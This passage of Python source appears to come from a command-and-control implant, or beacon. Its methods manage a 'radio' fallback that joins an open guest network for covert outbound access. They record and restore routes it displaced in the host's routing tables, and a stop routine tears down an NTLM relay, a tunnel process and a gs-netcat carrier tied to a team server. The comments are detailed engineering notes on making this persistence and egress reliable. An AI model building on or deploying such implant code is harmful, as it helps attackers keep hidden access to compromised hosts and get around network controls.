                                   _WAY_OUT_RADIO_ROUTE_VERSION)
        if (isinstance(found, dict)
                and found.get("displaced") == record.get("displaced")
                and found.get("tries") == record.get("tries")):
            return True
        logger.warning(
            "way out: the record of a displaced route in %s could not be "
            "brought up to date, so what this answer says about it is what "
            "was attempted and not what is on the disk", record)
        return False

    def _radio_ledger_forget_displacement(self, found: dict) -> bool:
        """Give up on the displacement and keep what the rung installed.

        **`installed` stays**, in all three branches that give up on a
        route: the shape is not one this rung writes, the device is
        gone, or the kernel refused the replay three times. It is the
        half that stops a *later* install reading this rung's own
        leftover route as an operator's -- measured over four processes:
        with the whole record removed, the rung's own route was still in
        the table, the next climb recorded it as a displacement, and the
        sweep after that installed an open guest network's gateway as
        the default inside the operator's own policy table and wrote a
        clean line on the trail. That is verbatim the Critical this file
        exists to prevent. One branch had this ruling and its two
        siblings did not.

        `_radio_sweep_finish` retires what is left once the kernel
        confirms the rung's own route has gone.
        """
        kept = dict(found)
        kept["displaced"] = ""
        kept.pop("tries", None)
        return self._radio_ledger_put(kept)

    def _radio_ledger_tried(self, found: dict, output: str) -> str:
        """Count one start that could not put the route back.

        Answers **what became of the record**, as a clause for the
        sentence that goes on the trail: "kept for two more starts" and
        "dropped after three" are different things to tell an operator
        reading it, and the caller cannot know which happened without
        counting again.

        One counter for **both** ways a replay does not happen -- a
        command the kernel refused, and a table this sweep will not
        write over -- because the second returned before the counter and
        was retried at every start for ever: six starts, six identical
        `rolled: false` lines, measured. The counter exists for exactly
        that, one branch over.
        """
        tries = found.get("tries")
        # Bounded both ways: a count out of this file is read, and a
        # file in a directory this euid owns is still a number nothing
        # else validates -- `isinstance(True, int)` is True, and a
        # 400-digit JSON integer is a legal `int`. Anything that is not
        # a small positive count starts again at one, which costs at
        # most three more starts.
        tries = (tries + 1
                 if isinstance(tries, int) and not isinstance(tries, bool)
                 and 0 < tries < _WAY_OUT_RADIO_ROUTE_TRIES else 1)
        spec = found["displaced"]
        if tries >= _WAY_OUT_RADIO_ROUTE_TRIES:
            logger.warning(
                "way out: the sweep could not put back the route an earlier "
                "run displaced in table %s (%r) in %d starts%s. That route "
                "is gone until something else re-adds it; what this rung "
                "installed is still on record, because that is what tells "
                "its own route from an operator's",
                self._RADIO_TABLE, spec, tries,
                ": %s" % output.strip() if output.strip() else "")
            if not self._radio_ledger_forget_displacement(found):
                return ("the displacement could not be dropped from the "
                        "record, which this process cannot write, so the "
                        "next start will try again")
            return ("the displacement is dropped after %d starts that could "
                    "not put it back, and what this rung installed stays on "
                    "record" % tries)
        else:
            logger.warning(
                "way out: the sweep could not put back the route an earlier "
                "run displaced in table %s (%r)%s. It will try %d more "
                "time(s)", self._RADIO_TABLE, spec,
                ": %s" % output.strip() if output.strip() else "",
                _WAY_OUT_RADIO_ROUTE_TRIES - tries)
            kept = dict(found)
            kept["tries"] = tries
            if not self._radio_ledger_put(kept):
                return ("the record is kept, and the count of starts that "
                        "could not put it back is not, because this process "
                        "cannot write it -- so the bound on retries is not "
                        "in force")
        return ("the record is kept for %d more start(s)"
                % (_WAY_OUT_RADIO_ROUTE_TRIES - tries))

    def _radio_route_left(self, replayed: str,
                          mine: Optional[str] = None) -> Optional[str]:
        """Whatever metric-less default is still in this rung's table.

        Named rather than deleted: this sweep holds no record for a
        route it did not install, and a default worded as this rung
        words its own can be an operator's.

        **Any such default, not only one via the current lease's
        gateway.** The gateway was the test, so the rung's own route
        from an *earlier* lease was neither replayed nor named -- it
        simply did not appear, and `route_left` said `""`. The route
        this sweep has just put back is excluded, because naming it two
        lines after saying it was restored says the opposite.

        **And it takes no interface.** It had one, as a guard rather
        than a filter -- the reading is device-blind, by the same ruling
        the ledger carries -- so on a host with no discoverable radio
        the trail got `""`, which reads as "the table is clean" for a
        table nobody looked in. `None` is "not asked", which is the
        distinction every other reader in this rung carries and the one
        field an operator reads did not.
        """
        # `""` as the thing being installed: nothing in the table can
        # equal it, so `already` cannot fire -- which is why the answer
        # is read and the flag is not. The first form of this took the
        # flag into account and that arm was unreachable: `ip route
        # show` renders a device-only default as `default dev rad0
        # scope link`, never as the bare string this would have had to
        # match.
        displaced, _already = self._radio_table_route("")
        if displaced is None:
            return None
        if not displaced or displaced == replayed:
            return ""
        # **And the record is asked**, rather than the sentence
        # claiming it cannot be: `_radio_replay_ledger` read
        # `installed` moments earlier in this same call, so where the
        # leftover route *is* that spec, this says so. Handed in by the
        # caller, which read it before the replay: re-reading it here
        # saw a record the give-up arm may have just rewritten.
        logger.warning(
            "way out: table %s still holds `%s` after the sweep. %s",
            self._RADIO_TABLE, displaced,
            "That is the route an earlier run of this process installed, "
            "by its own record -- residue, and this sweep does not delete "
            "a route it cannot see the far side of; roll the rung back or "
            "take it out by hand" if mine and displaced == mine
            else "If an earlier run of this process put it there it is "
                 "residue; if an operator did, it is theirs -- there is no "
                 "record naming it either way, so it is left")
        return displaced


    def _radio_devices_of(self, addresses: List[str]
                          ) -> Optional[Dict[str, str]]:
        """Which device holds each of `addresses`: `{address: device}`.

        `""` for an address no device holds, and **`None` for "the
        kernel could not be asked"** -- the distinction every other
        reader in this rung carries, and the one the first form of this
        did not: a failed `ip -o addr show` answered `""`, which the
        caller read as "nobody holds it" and acted on.

        Per address and not "the first one found", because the marks can
        name more than one address -- `ip addr replace B` does not
        remove `from A` -- and one answer for a list made one stray mark
        refuse the sweep for all of them.

        `parts[1]` is the device and `ip` prints it exactly, including
        for a secondary (`... scope global secondary rad0`) and for a
        label alias (`rad0:1`, where `parts[1]` is still `rad0`) --
        measured.
        """
        found = dict.fromkeys(addresses, "")
        code, output = self._radio_run(["ip", "-o", "addr", "show"])
        if code != 0:
            return None
        for line in output.splitlines():
            parts = line.split()
            if len(parts) < 4 or "inet" not in parts:
                continue
            shown = parts[parts.index("inet") + 1].partition("/")[0]
            if shown in found and not found[shown]:
                # `parts[1]` is the device: `ip -o addr show` puts the
                # colon on the index (`3: wlan0    inet ...`), and an
                # IPv4 label alias prints the label at the *end* of the
                # line, not here -- measured. A `.rstrip(":")` stood
                # here and never had anything to strip.
                found[shown] = parts[1]
        return found

    def _way_out_sweep_said(self, marked: Optional[List[str]], rolled: bool,
                            why: str, outcome: str = "",
                            route_left: Optional[str] = None) -> None:
        """One sweep line on the trail, whatever the sweep decided.

        One writer, because the three shapes this had carried different
        keys: a reader taking `entry["outcome"]` over the sweep's lines
        got a `KeyError` on two of three.
        """
        self._way_out_append_trail({
            "event": "sweep",
            "verb": "radio",
            "why": why,
            # `None` where the kernel could not be asked, which is
            # not the same claim as `[]` -- "nothing of this rung's was
            # found". The sibling field carries that distinction and
            # the page makes a point of it.
            "found": list(marked) if marked is not None else None,
            "rolled": rolled,
            "outcome": outcome,
            "route_left": route_left,
            "at": time.time(),
        })

    def stop(self):
        self._running = False
        if self._thread:
            self._thread.join(timeout=5)
        if self._ntlm_relay:
            self._ntlm_relay.stop()
            self._ntlm_relay = None
        # The beacon is the only way to task the tunnel, so a tunnel that
        # outlived it would be a process nothing could reach and nothing
        # could stop. The record is left in place: see `_tunnel_stop`.
        if self._tunnel_proc is not None and self._tunnel_proc.poll() is None:
            logger.info("Beacon stopping: taking tunnel child pid %d with it",
                        self._tunnel_proc.pid)
            self._tunnel_stop()
        # And the carrier, for a sharper reason: a `gs-netcat` left behind
        # keeps this implant's address on the relay network occupied with
        # nothing behind it, so the team server's carrier would pair with
        # it on every check-in and the implant would look reachable while
        # being gone.
        self._gsocket_stop()
        # **And the radio rung, for exactly the reason the two above give
        # together.** Its benefit is `_way_out_source` -- an in-memory
        # bind that dies with this process -- and its residue is an
        # association, a lease, a DHCP client, an address, a scoped route
        # and a source rule, none of which does. `raccoon-beacon.service`
        # is `Restart=always`, so a restart left an implant associated to
        # a guest SSID with nothing bound to it and a client renewing
        # there for the life of the device. Rolled back here rather than
        # left, and the page says "until the device is restarted or the
        # rung is rolled back" -- a unit restart is neither, which is
        # what made this wrong.
        if self._way_out_source:
            iface, _why = self._radio_iface()
            logger.info("Beacon stopping: rolling the radio rung back, "
                        "because the bind that makes it useful does not "
                        "outlive this process")
            # **No `if iface:` here.** The refusal belongs to
            # `_radio_rollback_report`, which is the ruling that method
            # already made about the prefix and about the empty
            # interface: two callers each deciding when a rollback is
            # possible is how rung 4 came to claim one that had not
            # happened. With the radio gone it drops the bind, logs what
            # may be left on a device that is not there any more, and
            # runs nothing.
            # **The report and not only the sentence**, which is the
            # half `_radio_rollback` throws away: a teardown that ran
            # every step and left an address on an open network is the
            # one thing this line has to be able to say, and the line
            # said "a rollback happened" and stopped there. Its sibling
            # in the sweep carries `rolled`; this is the same ruling one
            # caller over, which is the species this review keeps
            # finding.
            answer, rolled = self._radio_rollback_report(
                iface or "", self._way_out_source,
                "the beacon is stopping")
            # **And onto the trail**, because the trail is the only
            # record that outlives this process and this is a change to
            # the device: every *attempt* writes a line, and the
            # teardown that undoes one wrote none, so a trail read after
            # a deployment said the rung had been taken up and never
            # said it came down. `_way_out_append_trail` and not
            # `_way_out_record_attempt`: a teardown is not an attempt
            # and must not touch the window's `spent`.
            self._way_out_append_trail({
                "event": "rollback",
                "verb": "radio",
                "why": "the beacon is stopping",
                "rolled": rolled,
                "outcome": answer,
                "at": time.time(),
            })
        logger.info("Beacon stopped")
